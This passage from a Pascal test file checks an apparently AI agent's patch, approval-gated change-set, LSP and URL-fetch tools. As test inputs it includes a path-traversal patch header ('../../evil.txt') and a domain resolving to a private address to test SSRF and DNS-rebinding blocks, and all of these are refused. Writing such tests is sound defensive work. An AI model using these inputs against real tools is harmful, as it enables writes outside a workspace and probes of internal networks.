    '--- a/created.txt'#10'+++ b/created.txt'#10'@@ -1,1 +1,1 @@'#10'-one'#10'+two'#10;

procedure TestPatchTargetsActualExecution;
var
  Paths: TStringArray;
  Err, Root: string;
  CS: TChangeSet;
  R: TToolResult;
  Facts: TFileChanges;
begin
  CheckTrue(PatchTargetPaths(kPatchTargetMix, Paths, Err), 'extracts mixed patch');
  CheckEqual('', Err, 'success clears error');
  CheckEqual(3, Length(Paths), 'all three distinct actual targets');
  CheckEqual('created.txt', Paths[0], 'first occurrence order');
  CheckEqual('updated.txt', Paths[1], 'update follows actual new path');
  CheckEqual('deleted.txt', Paths[2], 'delete follows actual old path');
  CheckTrue(ChangeSetBuild(kPatchTargetMix, CS, Err), 'same patch changeset');
  CheckEqual(4, Length(CS), 'operations remain ordered and repeated');
  CheckEqual(Paths[0], CS[0].Path, 'create selection shared');
  CheckEqual(Paths[1], CS[1].Path, 'update selection shared');
  CheckEqual(Paths[2], CS[2].Path, 'delete selection shared');
  CheckEqual(Paths[0], CS[3].Path, 'duplicate execution preserved');
  Root := MakeTmpDir;
  try
    WriteFileText(PathJoin2(Root, 'updated.txt'), 'old'#10);
    WriteFileText(PathJoin2(Root, 'deleted.txt'), 'gone'#10);
    CheckTrue(RunPatchFacts(Root, kPatchTargetMix, False, R), 'real mixed patch applied');
    CheckEqual('two'#10, ReadFileText(PathJoin2(Root, Paths[0])), 'repeated create/update disk');
    CheckEqual('new'#10, ReadFileText(PathJoin2(Root, Paths[1])), 'actual update disk');
    CheckFalse(Exists(PathJoin2(Root, Paths[2])), 'actual deletion disk');
    CheckFalse(Exists(PathJoin2(Root, 'unused-old.txt')), 'update source header untouched');
    Facts := DecodeFacts(R);
    CheckEqual(4, Length(Facts.Files), 'one fact per actual operation');
    CheckEqual(Paths[0], Facts.Files[0].Path, 'create fact target');
    CheckEqual(Paths[1], Facts.Files[1].Path, 'update fact target');
    CheckEqual(Paths[2], Facts.Files[2].Path, 'delete fact target');
    CheckEqual(Paths[0], Facts.Files[3].Path, 'duplicate fact retained');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestPatchTargetsDeleteOnly;
var
  Paths: TStringArray;
  Err: string;
begin
  CheckTrue(PatchTargetPaths('--- a/delete-only.txt'#10'+++ NUL'#10 +
    '@@ -1,1 +0,0 @@'#10'-gone'#10, Paths, Err), 'pure deletion target');
  CheckEqual(1, Length(Paths), 'deletion has one target');
  CheckEqual('delete-only.txt', Paths[0], 'old path retained for null destination');
end;

procedure TestPatchTargetsErrors;
var
  Paths: TStringArray;
  CS: TChangeSet;
  Err, Bad: string;
begin
  CheckTrue(PatchTargetPaths(kPatchTargetMix, Paths, Err), 'seed successful output');
  Bad := kPatchTargetMix + '--- a/missing.txt'#10;
  CheckFalse(PatchTargetPaths(Bad, Paths, Err), 'missing later target rejected');
  CheckEqual(0, Length(Paths), 'target error clears earlier output');
  CheckEqual(PatchNoTargetPathText(4), Err, 'actual operation index preserved');
  CheckFalse(ChangeSetBuild(Bad, CS, Err), 'changeset matches target rejection');
  CheckEqual(0, Length(CS), 'no partial changeset on bad later target');
  CheckFalse(PatchTargetPaths(kPatchTargetMix + 'unexpected line'#10, Paths, Err),
    'later parser error rejected');
  CheckEqual(0, Length(Paths), 'parse error clears all targets');
  CheckTrue(Err <> '', 'parser error is named');
  CheckFalse(PatchTargetPaths('', Paths, Err), 'empty patch rejected');
  CheckEqual(PatchNoFilesText, Err, 'empty parser error preserved');
  CheckFalse(PatchTargetPaths('--- /dev/null'#10'+++ /dev/null'#10, Paths, Err),
    'both null rejected by parser');
  CheckEqual(0, Length(Paths), 'both null no targets');
end;

procedure TestPatchTargetsCaps;
var
  Paths: TStringArray;
  Patch, Err: string;
  I: Integer;
begin
  Patch := '';
  for I := 1 to kPatchMaxFiles do
    Patch := Patch + '--- /dev/null'#10'+++ b/f' + IntToStr(I) + #10 +
      '@@ -0,0 +1,1 @@'#10'+x'#10;
  CheckTrue(PatchTargetPaths(Patch, Paths, Err), 'exact parser file cap accepted');
  CheckEqual(kPatchMaxFiles, Length(Paths), 'all cap targets present');
  CheckFalse(PatchTargetPaths(Patch + '--- /dev/null'#10'+++ b/overflow'#10 +
    '@@ -0,0 +1,1 @@'#10'+x'#10, Paths, Err), 'parser file cap enforced');
  CheckEqual(0, Length(Paths), 'file cap leaves no partial set');
  CheckEqual(PatchTooManyFilesText(kPatchMaxFiles), Err, 'file cap single source');
  CheckFalse(PatchTargetPaths(StringOfChar('x', kPatchMaxBytes + 1), Paths, Err),
    'parser byte cap enforced');
  CheckEqual(0, Length(Paths), 'byte cap leaves no targets');
  CheckEqual(PatchTooLargeText(kPatchMaxBytes), Err, 'byte cap single source');
end;

procedure TestPatchTargetsSpelling;
var
  Paths: TStringArray;
  Err: string;
begin
  CheckTrue(PatchTargetPaths('--- /dev/null'#13#10'+++ b/./same.txt'#13#10 +
    '--- /dev/null'#10'+++ b/same.txt'#10 +
    '--- /dev/null'#10'+++ b/./same.txt'#10 +
    '--- /dev/null'#10'+++ b/out.txt'#9'stamp'#10, Paths, Err), 'parser spelling');
  CheckEqual(3, Length(Paths), 'only exact duplicates removed');
  CheckEqual('./same.txt', Paths[0], 'dot spelling retained for runtime identity');
  CheckEqual('same.txt', Paths[1], 'raw alias remains distinct');
  CheckEqual('out.txt'#9'stamp', Paths[2], 'same header semantics as actual parser');
end;

procedure TestChangeSetApproveAll;
var
  CS, Next: TChangeSet;
  Err: string;
begin
  CheckTrue(ChangeSetBuild(kPatchTwoFiles, CS, Err), 'builds');
  Next := ChangeSetApproveAll(CS);
  CheckEqual(Int64(0), Int64(ChangeSetPendingCount(Next)), 'pending 0');
  CheckTrue(Next[0].Approved and Next[1].Approved, 'all approved');
  { 不可变：原值不动。 }
  CheckEqual(Int64(2), Int64(ChangeSetPendingCount(CS)), 'source holds');
end;

procedure TestChangeSetApproveOne;
var
  CS, Next: TChangeSet;
  Err: string;
begin
  CheckTrue(ChangeSetBuild(kPatchTwoFiles, CS, Err), 'builds');
  Next := ChangeSetApproveOne(CS, 'other.txt');
  CheckEqual(Int64(1), Int64(ChangeSetPendingCount(Next)), 'pending 1');
  CheckFalse(Next[0].Approved, 'first holds');
  CheckTrue(Next[1].Approved, 'second approved');
  CheckEqual(Int64(2), Int64(ChangeSetPendingCount(CS)), 'source holds');
  { 未知路径 fail-closed：一律不批。 }
  Next := ChangeSetApproveOne(CS, 'nope.txt');
  CheckEqual(Int64(2), Int64(ChangeSetPendingCount(Next)), 'unknown approves none');
end;

procedure TestPatchOutsideRoot;
var
  Root, Text: string;
  Ok: Boolean;
  Ran: Boolean;
  P: string;
begin
  Root := MakeTmpDir;
  try
    P := '--- a/x.txt' + #10 + '+++ b/../../evil.txt' + #10 +
      '@@ -0,0 +1,1 @@' + #10 + '+x' + #10;
    Ran := RunPatch(Root, P, False, Text, Ok);
    CheckFalse(Ran, 'outside root refused');
    CheckFalse(Ok, 'not ok');
  finally
    CleanupTmpDir(Root);
  end;
end;

{ P2-2 变更集门控落盘：未全批/空集 fail-closed，全批重入单源应用。 }
function RunChangeSet(const ARoot: string; const ASet: TChangeSet;
  ADry: Boolean; out AText: string; out AOk: Boolean): Boolean;
var
  Ctx: TToolContext;
  Exec: TExecCtx;
  Res: TToolResult;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := ARoot;
  Exec := ExecCtxFromToolCtx(Ctx);
  Result := ApplyApprovedChangeSet(Exec, ASet, ADry, Res);
  AOk := Res.Ok;
  if Res.Ok then
    AText := string(Res.Output)
  else
    AText := Res.Error;
end;

procedure MakeTwoFileRoot(out ARoot: string);
begin
  ARoot := MakeTmpDir;
  WriteFileText(PathJoinN([ARoot, 'note.txt']),
    'line one' + #10 + 'line two' + #10 + 'line three' + #10, PermDefault);
  WriteFileText(PathJoinN([ARoot, 'other.txt']),
    'old' + #10, PermDefault);
end;

procedure TestChangeSetApplyRefusesUnapproved;
var
  Root, Text: string;
  Ok: Boolean;
  CS: TChangeSet;
  Err: string;
begin
  MakeTwoFileRoot(Root);
  try
    CheckTrue(ChangeSetBuild(kPatchTwoFiles, CS, Err), 'builds');
    CheckFalse(RunChangeSet(Root, CS, False, Text, Ok), 'unapproved refused');
    CheckFalse(Ok, 'not ok');
    CheckTrue(Pos('not fully approved', Text) > 0, 'names pending');
    CheckEqual('old' + #10, ReadFileText(PathJoinN([Root, 'other.txt'])),
      'file untouched');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestChangeSetApplyPartialRefuses;
var
  Root, Text: string;
  Ok: Boolean;
  CS: TChangeSet;
  Err: string;
begin
  MakeTwoFileRoot(Root);
  try
    CheckTrue(ChangeSetBuild(kPatchTwoFiles, CS, Err), 'builds');
    CS := ChangeSetApproveOne(CS, 'note.txt');
    CheckFalse(RunChangeSet(Root, CS, False, Text, Ok), 'partial refused');
    CheckTrue(Pos('1 file(s) pending', Text) > 0, 'counts pending');
    CheckEqual('line two' + #10 + 'line three' + #10,
      Copy(ReadFileText(PathJoinN([Root, 'note.txt'])), 10, MaxInt),
      'first file untouched');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestChangeSetApplyEmptyRefuses;
var
  Root, Text: string;
  Ok: Boolean;
  CS: TChangeSet;
begin
  Root := MakeTmpDir;
  try
    CS := nil;
    CheckFalse(RunChangeSet(Root, CS, False, Text, Ok), 'empty refused');
    CheckTrue(Pos('empty', Text) > 0, 'names empty');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestChangeSetApplyApprovedRoundtrip;
var
  Root, Text: string;
  Ok: Boolean;
  CS: TChangeSet;
  Err: string;
begin
  MakeTwoFileRoot(Root);
  try
    CheckTrue(ChangeSetBuild(kPatchTwoFiles, CS, Err), 'builds');
    CS := ChangeSetApproveAll(CS);
    CheckTrue(RunChangeSet(Root, CS, False, Text, Ok), 'applies');
    CheckTrue(Ok, 'ok');
    CheckEqual('line one' + #10 + 'LINE TWO' + #10 + 'line three' + #10,
      ReadFileText(PathJoinN([Root, 'note.txt'])), 'first patched');
    CheckEqual('new' + #10,
      ReadFileText(PathJoinN([Root, 'other.txt'])), 'second patched');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestChangeSetApplyDryRun;
var
  Root, Text: string;
  Ok: Boolean;
  CS: TChangeSet;
  Err: string;
begin
  MakeTwoFileRoot(Root);
  try
    CheckTrue(ChangeSetBuild(kPatchTwoFiles, CS, Err), 'builds');
    CS := ChangeSetApproveAll(CS);
    CheckTrue(RunChangeSet(Root, CS, True, Text, Ok), 'dry runs');
    CheckTrue(Ok, 'dry ok');
    CheckEqual('old' + #10, ReadFileText(PathJoinN([Root, 'other.txt'])),
      'dry touches nothing');
  finally
    CleanupTmpDir(Root);
  end;
end;

{ ── Wave 3 刀 11：LSP 感知 ─────────────────────────────────────────────── }

procedure TestLspFrameEncode;
begin
  CheckEqual('Content-Length: 2'#13#10#13#10'{}', LspFrameEncode('{}'),
    'header');
end;

procedure TestLspFrameDecodeSplit;
var
  Buf, Body: string;
begin
  Buf := 'Content-Length: 7'#13#10#13#10'{"a"';
  CheckFalse(LspFrameDecode(Buf, Body), 'partial waits');
  Buf := Buf + ':1}trail';
  CheckTrue(LspFrameDecode(Buf, Body), 'full decodes');
  CheckEqual('{"a":1}', Body, 'body');
  CheckEqual('trail', Buf, 'remainder kept');
end;

procedure TestLspFrameRejectsHuge;
var
  Buf, Body: string;
begin
  Buf := 'Content-Length: 999999999'#13#10#13#10'{}';
  CheckFalse(LspFrameDecode(Buf, Body), 'huge rejected');
end;

procedure TestLspOpNames;
var
  Op: TLspOperation;
begin
  CheckTrue(LspOperationFromStr('symbols', Op), 'symbols');
  CheckTrue(Op = lopSymbols, 'enum');
  CheckTrue(LspOperationFromStr('callers', Op), 'callers');
  CheckTrue(LspOperationFromStr('callees', Op), 'callees');
  CheckFalse(LspOperationFromStr('hover', Op), 'hover deferred');
  CheckEqual('references', LspOperationToStr(lopReferences), 'to str');
end;

procedure TestLspLangMap;
begin
  CheckEqual('python', LspLanguageForFile('a.py'), 'py');
  CheckEqual('typescript', LspLanguageForFile('b.tsx'), 'tsx');
  CheckEqual('rust', LspLanguageForFile('c.rs'), 'rs');
  CheckEqual('go', LspLanguageForFile('d.go'), 'go');
  CheckEqual('c', LspLanguageForFile('e.cpp'), 'cpp');
  CheckEqual('', LspLanguageForFile('f.md'), 'md none');
end;

procedure TestLspTextsSingleSource;
begin
  CheckEqual('lsp: ', kLspPrefix, 'prefix single-source');
  CheckEqual('lsp: bad response json', LspText('bad response json'), 'pure single-source');
  CheckEqual('lsp: no result', LspText('no result'), 'pure single-source');
end;

{ R820：JSON-RPC 版本文面单源（request + notify 两入口真路同词；成帧后含入断言） }
procedure TestLspJsonRpcVersionSingleSource;
var
  Req, Notify: string;
begin
  CheckEqual('2.0', kLspJsonRpcVersion, 'const single-source');
  Req := LspBuildRequest(7, 'textDocument/diagnostic', '');
  CheckTrue(Pos('"jsonrpc":"' + kLspJsonRpcVersion + '"', Req) > 0,
    'request leg single-source');
  Notify := LspBuildNotify('textDocument/didOpen', '');
  CheckTrue(Pos('"jsonrpc":"' + kLspJsonRpcVersion + '"', Notify) > 0,
    'notify leg single-source');
end;

procedure TestLspSymbolsDocInfo;
var
  Syms: TLspSymbolArray;
  OutText: string;
begin
  CheckTrue(LspParseSymbols(
    '[{"name":"foo","kind":12,"selectionRange":{"start":{"line":9,"character":4}},' +
    '"children":[{"name":"bar","kind":6,"selectionRange":{"start":{"line":11,"character":8}}}]},' +
    '{"name":"Cls","kind":5,"location":{"uri":"file:///r/a.py","range":{"start":{"line":1,"character":0}}}}]',
    Syms), 'parse');
  CheckEqual(Int64(3), Int64(Length(Syms)), 'three');
  CheckEqual('foo', Syms[0].Name, 'parent');
  CheckEqual(Int64(10), Int64(Syms[0].Line), '1-based');
  CheckEqual('foo.bar', Syms[1].Name, 'flattened');
  CheckEqual(Int64(12), Int64(Syms[1].Line), 'child line');
  CheckEqual('file:///r/a.py', Syms[2].Uri, 'info uri');
  OutText := FormatLspSymbols(Syms, False);
  CheckTrue(Pos('foo.bar', OutText) > 0, 'formatted');
end;

procedure TestLspLocationsMixed;
var
  Locs: TLspLocationArray;
  OutText: string;
begin
  CheckTrue(LspParseLocations(
    '[[{"uri":"file:///r/b.py","range":{"start":{"line":4,"character":1}}},' +
    '{"targetUri":"file:///r/c.py","targetRange":{"start":{"line":0,"character":0}}}]]',
    Locs), 'parse');
  CheckEqual(Int64(2), Int64(Length(Locs)), 'two');
  CheckEqual(Int64(5), Int64(Locs[0].Line), 'loc line');
  CheckEqual(Int64(2), Int64(Locs[0].Character), 'loc char');
  CheckEqual(Int64(1), Int64(Locs[1].Line), 'link line');
  OutText := FormatLspLocations('references', Locs, False);
  CheckTrue(Pos('/r/b.py:5:2', OutText) > 0, 'formatted');
end;

procedure TestLspCallsInOut;
var
  Calls: TLspCallArray;
  OutText: string;
begin
  CheckTrue(LspParseCalls(
    '[{"from":{"name":"caller1","uri":"file:///r/d.py","range":{"start":{"line":7,"character":2}}},"fromRanges":[]}]',
    True, Calls), 'in parse');
  CheckEqual(Int64(1), Int64(Length(Calls)), 'one caller');
  CheckEqual('caller1', Calls[0].Name, 'caller name');
  CheckTrue(LspParseCalls(
    '[{"to":{"name":"callee1","uri":"file:///r/e.py","selectionRange":{"start":{"line":3,"character":0}}}}]',
    False, Calls), 'out parse');
  CheckEqual('callee1', Calls[0].Name, 'callee name');
  OutText := FormatLspCalls('callers', Calls, False);
  CheckTrue(Pos('callee1', OutText) > 0, 'formatted');
end;

procedure TestLspDiagnosticsPull;
var
  Diags: TLspDiagnosticArray;
  B: string;
begin
  CheckTrue(LspParseDiagnostics(
    '{"items":[{"range":{"start":{"line":2,"character":5}},"severity":1,"message":"boom"},' +
    '{"range":{"start":{"line":0,"character":0}},"message":"note"}]}',
    Diags), 'parse');
  CheckEqual(Int64(2), Int64(Length(Diags)), 'two');
  CheckEqual(Int64(1), Int64(Diags[0].Severity), 'severity kept');
  CheckEqual(Int64(3), Int64(Diags[1].Severity), 'default info');
  B := FormatDiagnosticsBlock('a.py', Diags);
  CheckTrue(Pos('<diagnostics path="a.py">', B) > 0, 'open tag');
  CheckTrue(Pos('a.py:3:6 [error] boom', B) > 0, 'item line');
  CheckTrue(Pos('</diagnostics>', B) > 0, 'close tag');
end;

procedure TestLspDiagBlockClean;
var
  Diags: TLspDiagnosticArray;
begin
  SetLength(Diags, 0);
  CheckTrue(Pos('(clean)', FormatDiagnosticsBlock('a.py', Diags)) > 0,
    'clean marker');
end;

procedure TestLspDefaultsFive;
var
  Specs: TLspServerSpecArray;
  Names: string;
  I: Integer;
begin
  Specs := DefaultLspServers;
  CheckEqual(Int64(5), Int64(Length(Specs)), 'five servers');
  Names := '';
  for I := 0 to High(Specs) do
  begin
    Names := Names + Specs[I].Name + ';';
    CheckTrue(Specs[I].Enabled, 'enabled');
    CheckTrue(Length(Specs[I].Candidates) > 0, 'candidate');
    CheckTrue(Length(Specs[I].Languages) > 0, 'language');
  end;
  CheckTrue(Pos('python;', Names) > 0, 'python');
  CheckTrue(Pos('typescript;', Names) > 0, 'typescript');
  CheckTrue(Pos('rust;', Names) > 0, 'rust');
  CheckTrue(Pos('go;', Names) > 0, 'go');
  CheckTrue(Pos('clangd;', Names) > 0, 'clangd');
end;

procedure TestLspConfigRoundtrip;
var
  Specs, Back: TLspServerSpecArray;
  J, Err: string;
begin
  J := LspServersToJson(DefaultLspServers);
  CheckTrue(TryParseLspServers(J, Back, Err), 'roundtrip: ' + Err);
  CheckEqual(Int64(5), Int64(Length(Back)), 'five back');
  CheckEqual('python', Back[0].Name, 'name kept');
  CheckEqual(Int64(2), Int64(Length(Back[0].Candidates)), 'fallback kept');
  CheckFalse(TryParseLspServers('{}', Back, Err), 'missing rejected');
  CheckFalse(TryParseLspServers('{"servers":[{"name":"x"}]}', Back, Err),
    'incomplete rejected');
end;

type
  TFakeLspTransport = class(TInterfacedObject, ILspTransport)
  public
    DidOpenSeen: Boolean;
    DidOpenUri: string;
    constructor Create;
    function Start(out Err: string): Boolean;
    procedure Stop;
    function IsRunning: Boolean;
    function Request(const AMethod, AParamsJson: string;
      out AResultJson: string; out Err: string): Boolean;
    procedure Notify(const AMethod, AParamsJson: string);
  end;

constructor TFakeLspTransport.Create;
begin
  inherited Create;
end;

function TFakeLspTransport.Start(out Err: string): Boolean;
begin
  Err := '';
  Result := True;
end;

procedure TFakeLspTransport.Stop;
begin
end;

function TFakeLspTransport.IsRunning: Boolean;
begin
  Result := True;
end;

function TFakeLspTransport.Request(const AMethod, AParamsJson: string;
  out AResultJson: string; out Err: string): Boolean;
begin
  Result := True;
  Err := '';
  if AMethod = 'initialize' then
    AResultJson := '{"capabilities":{}}'
  else if AMethod = 'textDocument/documentSymbol' then
    AResultJson :=
      '[{"name":"fn","kind":12,"selectionRange":{"start":{"line":3,"character":0}}}]'
  else if AMethod = 'textDocument/definition' then
    AResultJson :=
      '[{"uri":"file:///r/decl.py","range":{"start":{"line":1,"character":2}}}]'
  else if AMethod = 'textDocument/prepareCallHierarchy' then
    AResultJson :=
      '[{"name":"fn","uri":"file:///r/a.py","range":{"start":{"line":3,"character":0}}}]'
  else if AMethod = 'callHierarchy/incomingCalls' then
    AResultJson :=
      '[{"from":{"name":"top","uri":"file:///r/t.py","range":{"start":{"line":0,"character":0}}}}]'
  else if AMethod = 'textDocument/diagnostic' then
    AResultJson :=
      '{"items":[{"range":{"start":{"line":0,"character":0}},"severity":2,"message":"wobble"}]}'
  else
  begin
    Err := 'fake: unknown method ' + AMethod;
    Result := False;
  end;
end;

procedure TFakeLspTransport.Notify(const AMethod, AParamsJson: string);
begin
  if AMethod = 'textDocument/didOpen' then
  begin
    DidOpenSeen := True;
    DidOpenUri := AParamsJson;
  end;
end;

function FakeLspFactory(const AExe: string; const AArgs: TStringArray;
  const ARoot: string): ILspTransport;
begin
  Result := TFakeLspTransport.Create;
end;

procedure LspFakeCtx(out Ctx: TToolContext; out Root: string);
begin
  Root := MakeTmpDir;
  WriteFileText(PathJoinN([Root, 'a.py']), 'def fn(): pass'#10, PermDefault);
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := Root;
end;

procedure TestLspManagerSymbolsFake;
var
  Ctx: TToolContext;
  Root: string;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  LspFakeCtx(Ctx, Root);
  try
    SetLspTransportFactory(@FakeLspFactory);
    try
      TryJsonParse('{"operation":"symbols","path":"a.py"}', Doc);
      Input := Doc.Root;
      CheckTrue(ToolLsp(Ctx, Input, Res), 'tool ok');
      CheckTrue(Res.Ok, 'result ok');
      CheckTrue(Pos('fn', string(Res.Text)) > 0, 'symbol out');
    finally
      ResetDefaultLspManager;
      SetLspTransportFactory(nil);
    end;
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestLspManagerDefinitionFake;
var
  Ctx: TToolContext;
  Root: string;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  LspFakeCtx(Ctx, Root);
  try
    SetLspTransportFactory(@FakeLspFactory);
    try
      TryJsonParse(
        '{"operation":"definition","path":"a.py","line":4,"character":1}',
        Doc);
      Input := Doc.Root;
      CheckTrue(ToolLsp(Ctx, Input, Res), 'tool ok');
      CheckTrue(Pos('/r/decl.py:2:3', string(Res.Text)) > 0, 'loc out');
    finally
      ResetDefaultLspManager;
      SetLspTransportFactory(nil);
    end;
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestLspManagerDiagnosticsFake;
var
  Ctx: TToolContext;
  Root: string;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  LspFakeCtx(Ctx, Root);
  try
    SetLspTransportFactory(@FakeLspFactory);
    try
      TryJsonParse('{"path":"a.py"}', Doc);
      Input := Doc.Root;
      CheckTrue(ToolLspDiagnostics(Ctx, Input, Res), 'tool ok');
      CheckTrue(Pos('<diagnostics path="a.py">', string(Res.Text)) > 0,
        'block');
      CheckTrue(Pos('[warning] wobble', string(Res.Text)) > 0, 'item');
    finally
      ResetDefaultLspManager;
      SetLspTransportFactory(nil);
    end;
  finally
    CleanupTmpDir(Root);
  end;
end;

{ ── K3-2 FetchUrl：fake 传输门测（无公网；裁决面由 permission K3-1 覆盖） ── }

type
  TFakeFetchTransport = class(TInterfacedObject, IFetchTransport)
  public
    { M9：记录调用方要求的上限（门测断言上限确实下推到传输层）。 }
    LastMaxBytes: Int64;
    Body: string;
    FailErr: string;
    Calls: Integer;
    LastUrl: string;
    LastTimeoutMs: Int64;
    function Get(const AUrl: string; ATimeoutMs: Int64; AMaxBytes: Int64;
      out ABody: string; out Err: string): Boolean;
  end;

var
  GFetchFake: IFetchTransport = nil;
  GFetchFakeObj: TFakeFetchTransport = nil;

function TFakeFetchTransport.Get(const AUrl: string; ATimeoutMs: Int64;
  AMaxBytes: Int64; out ABody: string; out Err: string): Boolean;
begin
  Inc(Calls);
  LastUrl := AUrl;
  LastTimeoutMs := ATimeoutMs;
  LastMaxBytes := AMaxBytes;
  if FailErr <> '' then
  begin
    ABody := '';
    Err := FailErr;
    Exit(False);
  end;
  ABody := Body;
  Err := '';
  Result := True;
end;

function K3FetchFactory: IFetchTransport;
begin
  Result := GFetchFake;
end;

{ K3 上下文装配（诚实路径：与生产 runtime InjectToolContextPerTool 同构——
  同一裁决面 NetAllowlist/NetDenylist/NetProfile + 配置帽直达 TToolContext；
  无测试后门，全局注入仅剩传输 fake）。 }
procedure K3FetchCtx(out Ctx: TToolContext);
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/ws/fetch';
  Ctx.NetAllowlist := TStringArray.Create('example.com');
  Ctx.NetProfile := ppWorkspace;
end;

procedure TestK3FetchClampBytes;
begin
  CheckEqual(Int64(65536), ClampFetchBytes(0), 'default output cap 64KiB (L6)');
  CheckEqual(Int64(65536), ClampFetchBytes(-5), 'negative default');
  CheckEqual(Int64(100), ClampFetchBytes(100), 'kept');
  CheckEqual(Int64(1048576), ClampFetchBytes(99999999), 'cap clamp');
end;

procedure TestK3FetchClampTimeout;
begin
  CheckEqual(Int64(30000), ClampFetchTimeoutMs(0), 'default 30s');
  CheckEqual(Int64(30000), ClampFetchTimeoutMs(-1), 'negative default');
  CheckEqual(Int64(5000), ClampFetchTimeoutMs(5000), 'kept');
  CheckEqual(Int64(120000), ClampFetchTimeoutMs(9999999), 'max clamp');
end;

procedure TestK3FetchGateBadUrl;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
begin
  K3FetchCtx(Ctx);
  TryJsonParse('{"url":"ftp://example.com/x"}', Doc);
  Input := Doc.Root;
  CheckFalse(ToolFetchUrl(Ctx, Input, Res), 'bad scheme refused');
  TryJsonParse('{"url":""}', Doc);
  Input := Doc.Root;
  CheckFalse(ToolFetchUrl(Ctx, Input, Res), 'empty refused');
  TryJsonParse('{"nourl":1}', Doc);
  Input := Doc.Root;
  CheckFalse(ToolFetchUrl(Ctx, Input, Res), 'missing refused');
end;

procedure TestK3FetchFakeTruncate;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
  I: Integer;
  Hold: IFetchTransport;
begin
  K3FetchCtx(Ctx);
  GFetchFakeObj := TFakeFetchTransport.Create;
  GFetchFake := GFetchFakeObj;
  Hold := GFetchFakeObj;
  try
    SetLength(GFetchFakeObj.Body, 200);
    for I := 1 to 200 do
      GFetchFakeObj.Body[I] := 'x';
    SetFetchTransportFactory(@K3FetchFactory);
    try
      TryJsonParse('{"url":"https://example.com/doc","max_bytes":10}', Doc);
      Input := Doc.Root;
      CheckTrue(ToolFetchUrl(Ctx, Input, Res), 'fake ok');
      CheckTrue(Pos('...[truncated: max_bytes reached]', string(Res.Text)) > 0,
        'trunc marker');
      CheckEqual('https://example.com/doc', GFetchFakeObj.LastUrl, 'url passed');
    finally
      SetFetchTransportFactory(nil);
    end;
  finally
    Hold := nil;
    GFetchFake := nil;
    GFetchFakeObj := nil;
  end;
end;

procedure TestK3FetchFakeFailure;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
  Hold: IFetchTransport;
begin
  K3FetchCtx(Ctx);
  GFetchFakeObj := TFakeFetchTransport.Create;
  GFetchFake := GFetchFakeObj;
  Hold := GFetchFakeObj;
  try
    GFetchFakeObj.Body := 'ok';
    GFetchFakeObj.FailErr := 'boom 500';
    SetFetchTransportFactory(@K3FetchFactory);
    try
      TryJsonParse('{"url":"https://example.com/doc"}', Doc);
      Input := Doc.Root;
      CheckFalse(ToolFetchUrl(Ctx, Input, Res), 'transport fail refused');
      CheckTrue(Pos('boom 500', string(Res.Error)) > 0, 'err surfaces');
    finally
      SetFetchTransportFactory(nil);
    end;
  finally
    Hold := nil;
    GFetchFake := nil;
    GFetchFakeObj := nil;
  end;
end;

procedure TestK3FetchResolve;
begin
  CheckEqual(Int64(30000), ResolveFetchTimeoutMs(0, 0), 'both empty default');
  CheckEqual(Int64(5000), ResolveFetchTimeoutMs(5000, 9000), 'explicit wins');
  CheckEqual(Int64(9000), ResolveFetchTimeoutMs(0, 9000), 'config fallback');
  CheckEqual(Int64(120000), ResolveFetchTimeoutMs(0, 999999), 'config clamped');
  CheckEqual(Int64(65536), ResolveFetchMaxBytes(0, 0), 'bytes default cap 64KiB (L6)');
  CheckEqual(Int64(100), ResolveFetchMaxBytes(100, 900), 'bytes explicit wins');
  CheckEqual(Int64(900), ResolveFetchMaxBytes(0, 900), 'bytes config fallback');
end;

{ ── R931：FetchUrl SSRF DNS 后验 + 重定向每跳复检（门测） ─────────────
  旧生产路只做字面量快拒与 allowlist 三道闸，`FetchDnsPostcheckAllows`
  有定义、有纯测试，但 ToolFetchUrl 从未调用：公网域名解析到 10/8 仍会
  交给传输面。重定向由 core.http 自动跟随，目标 host 不经门/解析后验。
  测试注入 resolver（生产默认 core NetResolveAll），断言拒绝发生在
  传输之前（transport calls=0），证明不是「先请求再报错」。 }

var
  GK3ResolveCalls: Integer;

function K3ResolvePublic(const AHost: string; out AIPs: TStringArray): Boolean;
begin
  AIPs := nil;
  Inc(GK3ResolveCalls);
  if AHost = '' then
    Exit(False);
  SetLength(AIPs, 1);
  AIPs[0] := '93.184.216.34';
  Result := True;
end;

function K3ResolvePrivate(const AHost: string; out AIPs: TStringArray): Boolean;
begin
  AIPs := nil;
  Inc(GK3ResolveCalls);
  SetLength(AIPs, 1);
  AIPs[0] := '10.0.0.5';
  Result := True;
end;

function K3ResolveFail(const AHost: string; out AIPs: TStringArray): Boolean;
begin
  AIPs := nil;
  Inc(GK3ResolveCalls);
  Result := False;
end;

procedure TestR931FetchDnsPostcheckBlocksPrivate;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
  Hold: IFetchTransport;
  Fat: TToolInvoke;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/ws/fetch';
  Ctx.NetAllowlist := TStringArray.Create('rebind.example', '10.0.0.5');
  Ctx.NetProfile := ppWorkspace;
  GFetchFakeObj := TFakeFetchTransport.Create;
  GFetchFake := GFetchFakeObj;
  Hold := GFetchFakeObj;
  try
    GFetchFakeObj.Body := 'must-not-be-fetched';
    SetFetchTransportFactory(@K3FetchFactory);
    try
      { 公网域名解析到私网：拒绝且传输零调用。 }
      GK3ResolveCalls := 0;
      SetFetchResolver(@K3ResolvePrivate);
      TryJsonParse('{"url":"https://rebind.example/x"}', Doc);
      Input := Doc.Root;
      CheckFalse(ToolFetchUrl(Ctx, Input, Res), 'private resolution refused');
